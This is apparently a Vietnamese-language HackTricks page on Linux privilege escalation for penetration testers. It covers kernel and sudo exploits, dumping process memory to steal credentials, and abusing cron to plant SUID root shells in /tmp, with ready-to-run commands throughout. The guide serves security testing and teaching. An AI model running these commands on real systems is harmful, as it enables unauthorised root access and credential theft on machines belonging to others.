# <span class="translation-source-anchor" id="linux-privilege-escalation"></span>Leo thang đặc quyền Linux

{{#include ../../../banners/hacktricks-training.md}}

Để tìm hiểu thêm về bối cảnh và các quy trình liệt kê trong lịch sử, hãy tham khảo g0tmi1k, Payatu, SANS, LPE Workshop, Linux-Privilege-Escalation và linux-private-i được liệt kê trong phần tài liệu tham khảo.<sup>[[5]](#references)[[6]](#references)[[7]](#references)[[10]](#references)[[11]](#references)[[13]](#references)</sup>

## <span class="translation-source-anchor" id="system-information"></span>Thông tin hệ thống

### <span class="translation-source-anchor" id="os-info"></span>Thông tin hệ điều hành

Hãy bắt đầu tìm hiểu về hệ điều hành đang chạy

```bash
(cat /proc/version || uname -a ) 2>/dev/null
lsb_release -a 2>/dev/null # old, not by default on many systems
cat /etc/os-release 2>/dev/null # universal on modern systems
```

### Đường dẫn

Nếu bạn **có quyền ghi vào bất kỳ thư mục nào trong biến `PATH`** , bạn có thể chiếm quyền một số thư viện hoặc tệp nhị phân:

```bash
echo $PATH
```

### <span class="translation-source-anchor" id="env-info"></span>Thông tin biến môi trường

Có thông tin đáng chú ý, mật khẩu hoặc khóa API nào trong các biến môi trường không?

```bash
(env || set) 2>/dev/null
```

### <span class="translation-source-anchor" id="kernel-exploits"></span>Khai thác kernel

Kiểm tra phiên bản kernel và xem có khai thác nào có thể dùng để leo thang đặc quyền hay không

Phần [Kernel/LPE/CVE](../../main-system-information/kernel-lpe-cves/README.md) tập hợp các trường hợp leo thang đặc quyền cục bộ và liên kết đến các bài viết chuyên sâu hơn về kernel Linux trong mục Khai thác nhị phân. Hãy xác minh bản dựng và cấu hình bị ảnh hưởng trước khi thử nghiệm một trường hợp.

```bash
cat /proc/version
uname -a
searchsploit "Linux Kernel"
```

Bạn có thể tìm thấy danh sách các kernel dễ bị tấn công và một số **mã khai thác đã biên dịch** tại đây: [https://github.com/lucyoa/kernel-exploits](https://github.com/lucyoa/kernel-exploits) và [mã khai thác của ExploitDB](https://gitlab.com/exploit-database/exploitdb-bin-sploits).<sup>[[12]](#references)</sup>\
Các trang khác có thể tìm thấy một số **mã khai thác đã biên dịch**: [https://github.com/bwbwbwbw/linux-exploit-binaries](https://github.com/bwbwbwbw/linux-exploit-binaries), [https://github.com/Kabot/Unix-Privilege-Escalation-Exploits-Pack](https://github.com/Kabot/Unix-Privilege-Escalation-Exploits-Pack)

Để trích xuất tất cả các phiên bản kernel dễ bị tấn công từ trang web đó, bạn có thể làm như sau:

```bash
curl https://raw.githubusercontent.com/lucyoa/kernel-exploits/master/README.md 2>/dev/null | grep "Kernels: " | cut -d ":" -f 2 | cut -d "<" -f 1 | tr -d "," | tr ' ' '\n' | grep -v "^\d\.\d$" | sort -u -r | tr '\n' ' '
```

Các công cụ có thể giúp tìm kiếm mã khai thác kernel:

[linux-exploit-suggester.sh](https://github.com/mzet-/linux-exploit-suggester)\
[linux-exploit-suggester2.pl](https://github.com/jondonas/linux-exploit-suggester-2)\
[linuxprivchecker.py](http://www.securitysift.com/download/linuxprivchecker.py) (chạy TRÊN máy nạn nhân, chỉ kiểm tra mã khai thác cho kernel 2.x)

Luôn **tìm kiếm phiên bản kernel trên Google**; có thể phiên bản kernel của bạn được nhắc đến trong một mã khai thác nào đó, nhờ vậy bạn sẽ biết chắc mã khai thác đó có hiệu lực.

Các kỹ thuật khai thác kernel bổ sung:

{{#ref}}
../../../binary-exploitation/linux-kernel-exploitation/adreno-a7xx-sds-rb-priv-bypass-gpu-smmu-kernel-rw.md
{{#endref}}
{{#ref}}
../../../binary-exploitation/linux-kernel-exploitation/arm64-static-linear-map-kaslr-bypass.md
{{#endref}}

### CVE-2016-5195 (DirtyCow)

Leo thang đặc quyền Linux - Linux Kernel <= 3.19.0-73.8

```bash
# make dirtycow stable
echo 0 > /proc/sys/vm/dirty_writeback_centisecs
g++ -Wall -pedantic -O2 -std=c++11 -pthread -o dcow 40847.cpp -lutil
https://github.com/dirtycow/dirtycow.github.io/wiki/PoCs
https://github.com/evait-security/ClickNRoot/blob/master/1/exploit.c
```

### <span class="translation-source-anchor" id="sudo-version"></span>Phiên bản sudo

Dựa trên các phiên bản sudo dễ bị tấn công được đề cập trong:

```bash
searchsploit sudo
```

Bạn có thể dùng lệnh grep này để kiểm tra phiên bản sudo có dễ bị tấn công hay không.

```bash
sudo -V | grep "Sudo ver" | grep "1\.[01234567]\.[0-9]\+\|1\.8\.1[0-9]\*\|1\.8\.2[01234567]"
```

### <span class="translation-source-anchor" id="sudo--1917p1"></span>Sudo phiên bản thấp hơn 1.9.17p1

Sudo bản thượng nguồn từ **1.9.14 đến 1.9.17** cho phép người dùng cục bộ không có đặc quyền nâng quyền lên root thông qua tùy chọn `--chroot` khi sudo tải `/etc/nsswitch.conf` từ một thư mục do người dùng kiểm soát; bản thượng nguồn đã khắc phục lỗi này trong **1.9.17p1**. Kiểm tra mọi tệp nhị phân sudo có bit setuid của root trong các đường dẫn liên quan, vì `sudo -V` chỉ báo cáo tệp nhị phân được chọn theo `PATH`. Các gói của bản phân phối có thể chuyển ngược bản sửa lỗi mà không thay đổi chuỗi phiên bản thượng nguồn, vì vậy hãy kiểm tra cả trạng thái của gói từ nhà cung cấp. Xem [thông báo của người bảo trì sudo](https://www.openwall.com/lists/oss-security/2025/06/30/3).<sup>[[28]](#references)[[29]](#references)</sup>

Đây là [PoC](https://github.com/pr0v3rbs/CVE-2025-32463_chwoot) để khai thác [lỗ hổng](https://nvd.nist.gov/vuln/detail/CVE-2025-32463) đó. Trước khi chạy khai thác, hãy đảm bảo phiên bản `sudo` của bạn dễ bị tấn công và hỗ trợ tính năng `chroot`.  

Để biết thêm thông tin, hãy xem [thông báo lỗ hổng](https://www.stratascale.com/resource/cve-2025-32463-sudo-chroot-elevation-of-privilege/) ban đầu.<sup>[[28]](#references)</sup>

### <span class="translation-source-anchor" id="sudo-host-based-rules-bypass-cve-2025-32462"></span>Bỏ qua quy tắc sudo dựa trên máy chủ (CVE-2025-32462)

Sudo bản thượng nguồn từ **1.8.8 đến 1.9.17** có thể đánh giá các quy tắc sudoers dựa trên máy chủ bằng cách dùng **tên máy chủ do người dùng cung cấp** từ `sudo -h <host>` thay vì **tên máy chủ thực**; bản thượng nguồn đã khắc phục lỗi này trong **1.9.17p1**. Người dùng vẫn phải có mục sudoers khớp trên máy chủ được chọn. Hãy xem xét các bản vá ngược của nhà cung cấp, các tệp nhị phân sudo thay thế cũng như chính sách cục bộ. Xem [thông báo của người bảo trì sudo](https://www.openwall.com/lists/oss-security/2025/06/30/2).<sup>[[29]](#references)</sup>

Requirements:
- Phiên bản sudo dễ bị tấn công
- Quy tắc sudoers dành riêng cho máy chủ (máy chủ không phải là tên máy chủ hiện tại hoặc `ALL`)

Mẫu sudoers ví dụ:

```
Host_Alias     SERVERS = devbox, prodbox
Host_Alias     PROD    = prodbox
alice          SERVERS, !PROD = NOPASSWD:ALL
```

Khai thác bằng cách giả mạo máy chủ được phép:

```bash
sudo -h devbox id
sudo -h devbox -i
```

Nếu quá trình phân giải tên đã chọn bị treo, hãy xác minh cách tên đó được phân giải trên máy chủ. Việc chỉ thấy tên trong nhật ký hoặc tệp cấu hình không có nghĩa là tên đó có thể phân giải được; thông thường, cần có quyền ghi đặc quyền để thay đổi `/etc/hosts`.

#### <span class="translation-source-anchor" id="sudo--v1828"></span>sudo phiên bản thấp hơn v1.8.28

Lỗi [bỏ qua UID Runas ở bản thượng nguồn](https://ubuntu.com/security/CVE-2019-14287) này đòi hỏi một quy tắc sudo có hiệu lực cho phép chạy lệnh với tư cách người dùng `ALL` nhưng loại trừ root, chẳng hạn như `(ALL, !root) /bin/bash`. Người gọi cũng phải được phép sử dụng quy tắc đó, bao gồm mọi yêu cầu xác thực. Kiểm tra thông báo của gói đã cài đặt: các nhà cung cấp đã chuyển ngược bản sửa lỗi vào những bản phát hành có phiên bản thượng nguồn hiển thị vẫn thấp hơn 1.8.28. Chỉ riêng quy tắc `!root` hoặc phiên bản cũ không xác nhận rằng hệ thống bị ảnh hưởng. Không thử chạy lệnh đặc quyền trong quá trình liệt kê thụ động.

```
sudo -u#-1 /bin/bash
```

### <span class="translation-source-anchor" id="dmesg-signature-verification-failed"></span>Xác minh chữ ký dmesg thất bại

Kiểm tra **hộp smasher2 của HTB** để xem **ví dụ** về cách khai thác lỗ hổng này

```bash
dmesg 2>/dev/null | grep "signature"
```

### <span class="translation-source-anchor" id="more-system-enumeration"></span>Liệt kê thêm thông tin hệ thống

```bash
date 2>/dev/null #Date
(df -h || lsblk) #System stats
lscpu #CPU info
lpstat -a 2>/dev/null #Printers info
```

## <span class="translation-source-anchor" id="enumerate-possible-defenses"></span>Liệt kê các cơ chế phòng vệ có thể có

### AppArmor

```bash
if [ `which aa-status 2>/dev/null` ]; then
    aa-status
  elif [ `which apparmor_status 2>/dev/null` ]; then
    apparmor_status
  elif [ `ls -d /etc/apparmor* 2>/dev/null` ]; then
    ls -d /etc/apparmor*
  else
    echo "Not found AppArmor"
fi
```

### Grsecurity

```bash
((uname -r | grep "\-grsec" >/dev/null 2>&1 || grep "grsecurity" /etc/sysctl.conf >/dev/null 2>&1) && echo "Yes" || echo "Not found grsecurity")
```

### PaX

```bash
(which paxctl-ng paxctl >/dev/null 2>&1 && echo "Yes" || echo "Not found PaX")
```

### Execshield

```bash
(grep "exec-shield" /etc/sysctl.conf || echo "Not found Execshield")
```

### SELinux

```bash
 (sestatus 2>/dev/null || echo "Not found sestatus")
```

### ASLR

```bash
cat /proc/sys/kernel/randomize_va_space 2>/dev/null
#If 0, not enabled
```

## <span class="translation-source-anchor" id="container-breakout"></span>Thoát khỏi container

Nếu bạn đang ở trong một container, hãy bắt đầu với phần bảo mật container sau đây, rồi chuyển sang các trang về hành vi lạm dụng đặc thù của từng runtime:


{{#ref}}
../../containers-namespaces/container-security/
{{#endref}}

## <span class="translation-source-anchor" id="drives"></span>Ổ đĩa

Kiểm tra **những gì đang được gắn kết và tháo gắn kết**, ở đâu và vì sao. Nếu thứ gì đó bị tháo gắn kết, bạn có thể thử gắn kết nó rồi kiểm tra xem có thông tin riêng tư nào không

```bash
ls /dev 2>/dev/null | grep -i "sd"
cat /etc/fstab 2>/dev/null | grep -v "^#" | grep -Pv "\W*\#" 2>/dev/null
#Check if credentials in fstab
grep -E "(user|username|login|pass|password|pw|credentials)[=:]" /etc/fstab /etc/mtab 2>/dev/null
```

## <span class="translation-source-anchor" id="useful-software"></span>Phần mềm hữu ích

Liệt kê các tệp nhị phân hữu ích

```bash
which nmap aws nc ncat netcat nc.traditional wget curl ping gcc g++ make gdb base64 socat python python2 python3 python2.7 python2.6 python3.6 python3.7 perl php ruby xterm doas sudo fetch docker lxc ctr runc rkt kubectl 2>/dev/null
```

Ngoài ra, hãy kiểm tra xem **có cài trình biên dịch nào không**. Điều này hữu ích nếu bạn cần dùng một khai thác kernel, vì bạn nên biên dịch nó trên máy mà bạn định sử dụng (hoặc trên một máy tương tự)

```bash
(dpkg --list 2>/dev/null | grep "compiler" | grep -v "decompiler\|lib" 2>/dev/null || yum list installed 'gcc*' 2>/dev/null | grep gcc 2>/dev/null; which gcc g++ 2>/dev/null || locate -r "/gcc[0-9\.-]\+$" 2>/dev/null | grep -v "/doc/")
```

### <span class="translation-source-anchor" id="vulnerable-software-installed"></span>Phần mềm dễ bị tấn công đã cài đặt

Kiểm tra **phiên bản của các gói và dịch vụ đã cài đặt**. Có thể có một phiên bản Nagios cũ (chẳng hạn) có thể bị khai thác để leo thang đặc quyền…\
Bạn nên kiểm tra thủ công phiên bản của những phần mềm đã cài đặt đáng ngờ nhất.

```bash
dpkg -l #Debian
rpm -qa #Centos
```

Nếu có quyền truy cập SSH vào máy, bạn cũng có thể dùng **OpenVAS** để kiểm tra phần mềm lỗi thời và dễ bị tấn công đã cài đặt trên máy.

> [!NOTE] > _Lưu ý rằng các lệnh này sẽ hiển thị rất nhiều thông tin mà phần lớn là vô ích; do đó, bạn nên dùng các ứng dụng như OpenVAS hoặc ứng dụng tương tự để kiểm tra xem phiên bản phần mềm đã cài đặt nào có lỗ hổng trước các khai thác đã biết_

## <span class="translation-source-anchor" id="processes"></span>Tiến trình

Hãy xem **những tiến trình nào** đang chạy và kiểm tra xem có tiến trình nào có **nhiều đặc quyền hơn mức cần thiết** không (chẳng hạn Tomcat chạy bằng root?)

```bash
ps aux
ps -ef
top -n 1
```

Luôn kiểm tra xem có [**trình gỡ lỗi electron/cef/chromium** nào đang chạy không; bạn có thể lợi dụng chúng để leo thang đặc quyền](../../software-information/electron-cef-chromium-debugger-abuse.md). **Linpeas** phát hiện chúng bằng cách kiểm tra tham số `--inspect` trong dòng lệnh của tiến trình.\
Ngoài ra, hãy **kiểm tra quyền của bạn đối với các tệp nhị phân của tiến trình**; có thể bạn ghi đè được tệp của ai đó.

### <span class="translation-source-anchor" id="cross-user-parent-child-chains"></span>Chuỗi tiến trình cha-con khác người dùng

Một tiến trình con chạy dưới quyền **người dùng khác** với tiến trình cha không mặc nhiên là độc hại, nhưng đây là một **tín hiệu cần phân loại** hữu ích. Một số chuyển đổi là bình thường (`root` khởi chạy một người dùng dịch vụ, trình quản lý đăng nhập tạo các tiến trình phiên), nhưng những chuỗi bất thường có thể cho thấy có trình bao bọc, công cụ hỗ trợ gỡ lỗi, cơ chế duy trì quyền truy cập hoặc ranh giới tin cậy thời gian chạy yếu.

Kiểm tra nhanh:

```bash
ps -eo pid,ppid,user,comm,args --sort=ppid
pstree -alp
```

Nếu phát hiện một chuỗi đáng ngờ, hãy kiểm tra dòng lệnh của tiến trình cha và tất cả các tệp ảnh hưởng đến hoạt động của nó (`config`, `EnvironmentFile`, tập lệnh trợ giúp, thư mục làm việc, các đối số có thể ghi). Trong một số trường hợp leo thang đặc quyền thực tế, bản thân tiến trình con không thể ghi được, nhưng **tệp cấu hình do tiến trình cha kiểm soát** hoặc chuỗi tập lệnh trợ giúp thì có.

### <span class="translation-source-anchor" id="deleted-executables-and-deleted-open-files"></span>Tệp thực thi đã xóa và tệp đang mở đã xóa

Các tạo tác trong thời gian chạy thường vẫn có thể truy cập được **sau khi bị xóa**. Điều này hữu ích cho cả việc leo thang đặc quyền lẫn khôi phục bằng chứng từ một tiến trình đã mở các tệp nhạy cảm.

Kiểm tra các tệp thực thi đã xóa:

```bash
pid=<PID>
ls -l /proc/$pid/exe
readlink /proc/$pid/exe
tr '\0' ' ' </proc/$pid/cmdline; echo
```

Nếu `/proc/<PID>/exe` trỏ đến `(deleted)`, tiến trình vẫn đang chạy ảnh nhị phân cũ từ bộ nhớ. Đây là tín hiệu mạnh cần điều tra vì:

- tệp thực thi đã bị xóa có thể chứa các chuỗi đáng chú ý hoặc thông tin xác thực
- tiến trình đang chạy có thể vẫn để lộ các bộ mô tả tệp hữu ích
- một tệp nhị phân đặc quyền đã bị xóa có thể cho thấy hành vi can thiệp gần đây hoặc nỗ lực xóa dấu vết

Thu thập các tệp đang mở đã bị xóa trên toàn hệ thống:

```bash
lsof +L1
```

Nếu tìm thấy một bộ mô tả đáng chú ý, hãy khôi phục trực tiếp:

```bash
ls -l /proc/<PID>/fd
cat /proc/<PID>/fd/<FD>
```

Điều này đặc biệt hữu ích khi một tiến trình vẫn đang mở một bí mật, tập lệnh, bản xuất cơ sở dữ liệu hoặc tệp cờ đã bị xóa.

### <span class="translation-source-anchor" id="process-monitoring"></span>Giám sát tiến trình

Bạn có thể dùng các công cụ như [**pspy**](https://github.com/DominicBreuker/pspy) để giám sát tiến trình. Công cụ này rất hữu ích để xác định các tiến trình dễ bị khai thác được thực thi thường xuyên hoặc khi một tập hợp điều kiện được đáp ứng.

#### <span class="translation-source-anchor" id="linux-procmon-under-sudo"></span>ProcMon trên Linux chạy bằng sudo

[ProcMon cho Linux](https://github.com/microsoft/ProcMon-for-Linux) có thể theo dõi các tiến trình và lệnh gọi hệ thống được chọn, đồng thời lưu dấu vết SQLite. Nếu `sudo -l` cho phép chạy lệnh `procmon` không bị giới hạn và có khả năng chạy với quyền root, hãy cân nhắc liệu lệnh đó có thể quan sát dữ liệu đầu vào hoặc đầu ra của tiến trình thuộc người dùng khác hay không. Quyền này chỉ là manh mối để xem xét: khả năng hỗ trợ của trình theo dõi, chính sách hiệu lực và hoạt động của một tiến trình phù hợp đều là yếu tố quan trọng. Tệp dấu vết có thể chứa bí mật, vì vậy hãy kiểm tra cẩn thận các bản xuất được phép và tránh thu thập dữ liệu của những tiến trình không liên quan.

### <span class="translation-source-anchor" id="process-memory"></span>Bộ nhớ tiến trình

Một số dịch vụ trên máy chủ lưu **thông tin xác thực dưới dạng văn bản thuần trong bộ nhớ**.\
Thông thường, bạn cần có **đặc quyền root** để đọc bộ nhớ của các tiến trình thuộc về người dùng khác. Vì vậy, cách này thường hữu ích hơn khi bạn đã là root và muốn tìm thêm thông tin xác thực.\
Tuy nhiên, hãy nhớ rằng **với tư cách người dùng thông thường, bạn có thể đọc bộ nhớ của các tiến trình mình sở hữu**.

> [!WARNING]
> Lưu ý rằng ngày nay, hầu hết các máy **đều không cho phép ptrace theo mặc định** , điều đó có nghĩa là bạn không thể kết xuất dữ liệu của các tiến trình khác thuộc về tài khoản người dùng không có đặc quyền của mình.
>
> Tệp _**/proc/sys/kernel/yama/ptrace_scope**_ kiểm soát quyền truy cập ptrace:
>
> - **kernel.yama.ptrace_scope = 0**: Có thể gỡ lỗi mọi tiến trình, miễn là chúng có cùng uid. Đây là cách ptrace hoạt động theo kiểu truyền thống.
> - **kernel.yama.ptrace_scope = 1**: Chỉ có thể gỡ lỗi tiến trình cha.
> - **kernel.yama.ptrace_scope = 2**: Chỉ quản trị viên mới có thể dùng ptrace, vì cần có quyền năng CAP_SYS_PTRACE.
> - **kernel.yama.ptrace_scope = 3**: Không thể theo dõi tiến trình nào bằng ptrace. Sau khi thiết lập giá trị này, cần khởi động lại để bật lại ptrace.

Một tiến trình có cùng UID tạm thời mở khóa kho mật khẩu có thể tạo thành một ranh giới thông tin xác thực riêng. Khi được phép theo dõi, một tiến trình đang chạy và có thể kết xuất dữ liệu có thể làm lộ mật khẩu kho thông qua các lệnh gọi hệ thống nhận dữ liệu đầu vào hoặc bộ nhớ của nó, dù bản thân tệp kho đã mã hóa vẫn được bảo vệ. `ptrace_scope=0` chỉ là một điều kiện tiên quyết: thông tin xác thực phải khớp nhau, tiến trình đích phải cho phép kết xuất dữ liệu, các mô-đun bảo mật Linux khác và thời gian tồn tại của tiến trình cũng đều là những yếu tố cần xét. Việc dùng một mục trong kho mật khẩu để đăng nhập Unix với quyền root cần được kiểm tra riêng về khả năng tái sử dụng thông tin xác thực. Hoạt động liệt kê thông thường nên báo cáo chính sách cùng các đường dẫn tiến trình hoặc kho mật khẩu tiềm năng, chứ không thu thập dữ liệu đầu vào hay in ra bí mật. Xem [tài liệu Yama của nhân Linux](https://cdn.kernel.org/doc/html/latest/admin-guide/LSM/Yama.html) và [các bước kiểm tra quyền truy cập ptrace](https://man7.org/linux/man-pages/man2/ptrace.2.html).

#### GDB

Ví dụ, nếu bạn có quyền truy cập vào bộ nhớ của một dịch vụ FTP, bạn có thể lấy vùng Heap và tìm kiếm thông tin xác thực bên trong đó.

```bash
gdb -p <FTP_PROCESS_PID>
(gdb) info proc mappings
(gdb) q
(gdb) dump memory /tmp/mem_ftp <START_HEAD> <END_HEAD>
(gdb) q
strings /tmp/mem_ftp #User and password
```

#### <span class="translation-source-anchor" id="gdb-script"></span>Tập lệnh GDB

```bash:dump-memory.sh
#!/bin/bash
#./dump-memory.sh <PID>
grep rw-p /proc/$1/maps \
    | sed -n 's/^\([0-9a-f]*\)-\([0-9a-f]*\) .*$/\1 \2/p' \
    | while read start stop; do \
    gdb --batch --pid $1 -ex \
    "dump memory $1-$start-$stop.dump 0x$start 0x$stop"; \
done
```

#### <span class="translation-source-anchor" id="procpidmaps--procpidmem"></span>/proc/$pid/maps và /proc/$pid/mem

Với một ID tiến trình nhất định, **maps cho biết bộ nhớ được ánh xạ như thế nào trong không gian** địa chỉ ảo của tiến trình đó; tệp này cũng hiển thị **quyền của từng vùng được ánh xạ**. Tệp giả **mem** **cho phép truy cập trực tiếp vào bộ nhớ của tiến trình**. Từ tệp **maps** , chúng ta biết được **những vùng bộ nhớ nào có thể đọc** và các độ lệch của chúng. Chúng ta dùng thông tin này để **dịch chuyển đến các vị trí trong tệp mem và kết xuất tất cả vùng có thể đọc** vào một tệp.

```bash
procdump()
(
    cat /proc/$1/maps | grep -Fv ".so" | grep " 0 " | awk '{print $1}' | ( IFS="-"
    while read a b; do
        dd if=/proc/$1/mem bs=$( getconf PAGESIZE ) iflag=skip_bytes,count_bytes \
           skip=$(( 0x$a )) count=$(( 0x$b - 0x$a )) of="$1_mem_$a.bin"
    done )
    cat $1*.bin > $1.dump
    rm $1*.bin
)
```

#### /dev/mem

`/dev/mem` cung cấp quyền truy cập vào bộ nhớ **vật lý** của hệ thống, chứ không phải bộ nhớ ảo. Có thể truy cập không gian địa chỉ ảo của kernel bằng /dev/kmem.\
Thông thường, `/dev/mem` chỉ cho phép **root** và nhóm **kmem** đọc.

```
strings /dev/mem -n10 | grep -i PASS
```

### <span class="translation-source-anchor" id="procdump-for-linux"></span>ProcDump dành cho Linux

ProcDump là phiên bản tái hiện trên Linux của công cụ ProcDump kinh điển thuộc bộ công cụ Sysinternals dành cho Windows. Tải công cụ tại [https://github.com/Sysinternals/ProcDump-for-Linux](https://github.com/Sysinternals/ProcDump-for-Linux)

```
procdump -p 1714

ProcDump v1.2 - Sysinternals process dump utility
Copyright (C) 2020 Microsoft Corporation. All rights reserved. Licensed under the MIT license.
Mark Russinovich, Mario Hewardt, John Salem, Javid Habibi
Monitors a process and writes a dump file when the process meets the
specified criteria.

Process:		sleep (1714)
CPU Threshold:		n/a
Commit Threshold:	n/a
Thread Threshold:		n/a
File descriptor Threshold:		n/a
Signal:		n/a
Polling interval (ms):	1000
Threshold (s):	10
Number of Dumps:	1
Output directory for core dumps:	.

Press Ctrl-C to end monitoring without terminating the process.

[20:20:58 - WARN]: Procdump not running with elevated credentials. If your uid does not match the uid of the target process procdump will not be able to capture memory dumps
[20:20:58 - INFO]: Timed:
[20:21:00 - INFO]: Core dump 0 generated: ./sleep_time_2021-11-03_20:20:58.1714
```

### <span class="translation-source-anchor" id="tools"></span>Công cụ

Để kết xuất bộ nhớ của một tiến trình, bạn có thể dùng:

- [**https://github.com/Sysinternals/ProcDump-for-Linux**](https://github.com/Sysinternals/ProcDump-for-Linux)
- [**https://github.com/hajzer/bash-memory-dump**](https://github.com/hajzer/bash-memory-dump) (root) - \_Bạn có thể tự xóa yêu cầu quyền root và kết xuất tiến trình do mình sở hữu
- Tập lệnh A.5 từ [**https://www.delaat.net/rp/2016-2017/p97/report.pdf**](https://www.delaat.net/rp/2016-2017/p97/report.pdf) (cần quyền root)

### <span class="translation-source-anchor" id="credentials-from-process-memory"></span>Thông tin xác thực trong bộ nhớ tiến trình

#### <span class="translation-source-anchor" id="manual-example"></span>Ví dụ thủ công

Nếu bạn thấy tiến trình xác thực đang chạy:

```bash
ps -ef | grep "authenticator"
root      2027  2025  0 11:46 ?        00:00:00 authenticator
```

Bạn có thể kết xuất tiến trình (xem các phần trước để biết những cách khác nhau nhằm kết xuất bộ nhớ của một tiến trình) rồi tìm thông tin xác thực trong bộ nhớ:

```bash
./dump-memory.sh 2027
strings *.dump | grep -i password
```

#### mimipenguin

Công cụ [**https://github.com/huntergregal/mimipenguin**](https://github.com/huntergregal/mimipenguin) sẽ **đánh cắp thông tin xác thực dạng văn bản thuần từ bộ nhớ** và từ một số **tệp phổ biến**. Công cụ cần quyền root để hoạt động bình thường.

| Tính năng                                           | Tên tiến trình         |
| ------------------------------------------------- | -------------------- |
| Mật khẩu GDM (máy tính để bàn Kali, Debian)       | gdm-password         |
| Gnome Keyring (máy tính để bàn Ubuntu, ArchLinux) | trình nền gnome-keyring |
| LightDM (máy tính để bàn Ubuntu)                          | lightdm              |
| VSFTPd (các kết nối FTP đang hoạt động)                   | vsftpd               |
| Apache2 (Các phiên HTTP Basic Auth đang hoạt động)         | apache2              |
| OpenSSH (Các phiên SSH đang hoạt động - sử dụng sudo)        | sshd:                |

#### <span class="translation-source-anchor" id="search-regexestruffleproc"></span>Biểu thức tìm kiếm/[truffleproc](https://github.com/controlplaneio/truffleproc)

```bash
# un truffleproc.sh against your current Bash shell (e.g. $$)
./truffleproc.sh $$
# coredumping pid 6174
Reading symbols from od...
Reading symbols from /usr/lib/systemd/systemd...
Reading symbols from /lib/systemd/libsystemd-shared-247.so...
Reading symbols from /lib/x86_64-linux-gnu/librt.so.1...
[...]
# extracting strings to /tmp/tmp.o6HV0Pl3fe
# finding secrets
# results in /tmp/tmp.o6HV0Pl3fe/results.txt
```

## <span class="translation-source-anchor" id="scheduledcron-jobs"></span>Tác vụ đã lên lịch/Cron

### <span class="translation-source-anchor" id="crontab-ui-alseambusher-running-as-root--web-based-scheduler-privesc"></span>Giao diện Crontab UI (alseambusher) chạy với quyền root – leo thang đặc quyền thông qua bộ lập lịch trên web

Nếu một bảng điều khiển web “Crontab UI” (alseambusher/crontab-ui) chạy với quyền root và chỉ liên kết với loopback, bạn vẫn có thể truy cập nó qua chuyển tiếp cổng cục bộ SSH và tạo một tác vụ có đặc quyền để leo thang.<sup>[[1]](#references)[[4]](#references)</sup>

Chuỗi điển hình
- Phát hiện cổng chỉ khả dụng qua loopback (ví dụ: 127.0.0.1:8000) và realm Basic Auth bằng `ss -ntlp` / `curl -v localhost:8000`
- Tìm thông tin đăng nhập trong các hiện vật vận hành:
  - Bản sao lưu/tập lệnh có `zip -P <password>`
  - Đơn vị systemd để lộ `Environment="BASIC_AUTH_USER=..."`, `Environment="BASIC_AUTH_PWD=..."`
- Tạo đường hầm và đăng nhập:
```bash
ssh -L 9001:localhost:8000 user@target
# browse http://localhost:9001 and authenticate
```
- Tạo một tác vụ có đặc quyền cao rồi chạy ngay (tạo shell SUID):
```bash
# Name: escalate
# Command:
cp /bin/bash /tmp/rootshell && chmod 6777 /tmp/rootshell
```
- Sử dụng nó:
```bash
/tmp/rootshell -p   # root shell
```

Tăng cường bảo mật
- Không chạy Crontab UI với quyền root; hãy giới hạn bằng một người dùng chuyên biệt và quyền tối thiểu
- Chỉ liên kết với localhost và đồng thời hạn chế truy cập bằng tường lửa/VPN; không tái sử dụng mật khẩu
- Tránh nhúng bí mật vào các tệp unit; hãy dùng kho bí mật hoặc EnvironmentFile chỉ root có quyền truy cập
- Bật kiểm tra/ghi nhật ký cho các lần thực thi tác vụ theo yêu cầu

Kiểm tra xem có tác vụ đã lên lịch nào dễ bị tấn công không. Có thể bạn tận dụng được việc một tập lệnh được thực thi bởi root (lỗ hổng ký tự đại diện? có thể sửa đổi các tệp mà root sử dụng không? dùng liên kết tượng trưng? tạo các tệp cụ thể trong thư mục mà root sử dụng?).

```bash
crontab -l
ls -al /etc/cron* /etc/at*
cat /etc/cron* /etc/at* /etc/anacrontab /var/spool/cron/crontabs/root 2>/dev/null | grep -v "^#"
```

Nếu dùng `run-parts`, hãy kiểm tra những tên nào thực sự sẽ được thực thi:

```bash
run-parts --test /etc/cron.hourly
run-parts --test /etc/cron.daily
```

Điều này giúp tránh kết quả dương tính giả. Thư mục định kỳ có quyền ghi chỉ hữu ích nếu tên tệp payload của bạn khớp với các quy tắc `run-parts` trên hệ thống.

### <span class="translation-source-anchor" id="cron-path"></span>Đường dẫn Cron

Ví dụ, bên trong _/etc/crontab_ , bạn có thể tìm thấy PATH: _PATH=**/home/user**:/usr/local/sbin:/usr/local/bin:/sbin:/bin:/usr/sbin:/usr/bin_

(_Lưu ý người dùng "user" có quyền ghi vào /home/user_)

Nếu người dùng root cố thực thi một lệnh hoặc tập lệnh bên trong crontab này mà không thiết lập đường dẫn. Ví dụ: _\* \* \* \* root overwrite.sh_\
Sau đó, bạn có thể lấy được shell root bằng cách sử dụng:

```bash
echo 'cp /bin/bash /tmp/bash; chmod +s /tmp/bash' > /home/user/overwrite.sh
#Wait cron job to be executed
/tmp/bash -p #The effective uid and gid to be set to the real uid and gid
```

### <span class="translation-source-anchor" id="cron-using-a-script-with-a-wildcard-wildcard-injection"></span>Cron sử dụng tập lệnh có ký tự đại diện (tiêm ký tự đại diện)

Nếu một tập lệnh được root thực thi có “\*” bên trong một lệnh, bạn có thể khai thác điều này để gây ra những chuyện bất ngờ (như leo thang đặc quyền). Ví dụ:

```bash
rsync -a *.sh rsync://host.back/src/rbd #You can create a file called "-e sh myscript.sh" so the script will execute our script
```

**Nếu ký tự đại diện được đặt sau một đường dẫn như** _**/some/path/\***_ **, thì không dễ bị khai thác (ngay cả** _./\*_ **cũng không).**

Đọc trang sau để biết thêm các thủ thuật khai thác ký tự đại diện:


{{#ref}}
../../interesting-files-permissions/wildcards-spare-tricks.md
{{#endref}}


### <span class="translation-source-anchor" id="bash-arithmetic-expansion-injection-in-cron-log-parsers"></span>Tiêm mở rộng số học Bash trong trình phân tích nhật ký cron

Phép toán số học của Bash có thể diễn giải văn bản không đáng tin cậy thành một biểu thức. Trong một số ngữ cảnh Bash bị ảnh hưởng, chỉ số mảng bên trong biểu thức đó có thể thực thi một phép thay thế lệnh. Nếu cron/trình phân tích chạy với đặc quyền đưa văn bản nhật ký do kẻ tấn công kiểm soát vào một phép so sánh số học như vậy, phép thay thế có thể chạy với danh tính của trình phân tích.<sup>[[22]](#references)</sup> Điều này phụ thuộc vào biểu thức Bash và phiên bản cụ thể; một chuỗi `$(...)0` đơn thuần trong biến đã mở rộng không phải tự thân là một minh chứng đáng tin cậy cho việc đánh giá lại.

